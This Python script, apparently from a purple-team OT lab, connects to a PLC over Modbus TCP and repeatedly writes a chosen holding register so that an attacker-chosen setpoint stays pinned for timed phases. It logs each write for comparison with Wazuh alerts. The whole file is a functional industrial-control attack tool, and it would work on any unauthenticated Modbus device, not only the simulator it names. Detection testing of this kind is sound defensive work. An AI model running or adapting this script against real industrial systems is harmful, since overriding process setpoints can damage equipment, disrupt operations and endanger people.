#!/usr/bin/env python3
"""Authorized Modbus setpoint-write exercise (PurpleLoop OT lab, against a PLC simulator).

Writes a Modbus holding register on the target PLC and holds the value, rewriting every --interval
seconds so the setpoint stays pinned for the hold. Prints the UTC time of every write so the exercise
can be lined up against the Wazuh alerts. Reads nothing secret; takes only a host and a list of
VALUE:HOLD phases.

Run it only against a system you own or are explicitly authorized to test.

Usage:
  attack_write.py HOST [PORT] VALUE:HOLD [VALUE:HOLD ...] [--register N] [--unit N] [--interval S]
  e.g. attack_write.py PLC_IP 502 1100:180
       attack_write.py PLC_IP 502 1430:120 1440:120

Requires: pymodbus 3.x  (python -m venv venv && venv/bin/pip install 'pymodbus>=3,<4')
"""
import argparse
import datetime
import sys
import time

from pymodbus.client import ModbusTcpClient


def utc():
    return datetime.datetime.now(datetime.timezone.utc).isoformat(timespec="milliseconds")


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("host")
    ap.add_argument("port", type=int, nargs="?", default=502)
    ap.add_argument("phases", nargs="+", help="VALUE:HOLD_SECONDS")
    ap.add_argument("--register", type=int, default=0)
    ap.add_argument("--unit", type=int, default=1)
    ap.add_argument("--interval", type=float, default=5.0)
    a = ap.parse_args()

    c = ModbusTcpClient(a.host, port=a.port)
    if not c.connect():
        print(f"{utc()} CONNECT FAILED {a.host}:{a.port}", flush=True)
        sys.exit(1)
    print(f"{utc()} connected {a.host}:{a.port} reg={a.register} unit={a.unit}", flush=True)
    try:
        for ph in a.phases:
            val_s, hold_s = ph.split(":")
            val, hold = int(val_s), float(hold_s)
            print(f"{utc()} PHASE start value={val} hold={hold}s", flush=True)
            end = time.time() + hold
            first = True
            while time.time() < end:
                rr = c.write_register(a.register, val, device_id=a.unit)
                print(f"{utc()} {'WRITE' if first else 'rewrite'} reg{a.register}={val} "
                      f"error={rr.isError()}", flush=True)
                first = False
                time.sleep(a.interval)
            print(f"{utc()} PHASE done value={val}", flush=True)
    finally:
        c.close()
        print(f"{utc()} closed", flush=True)


if __name__ == "__main__":
    main()
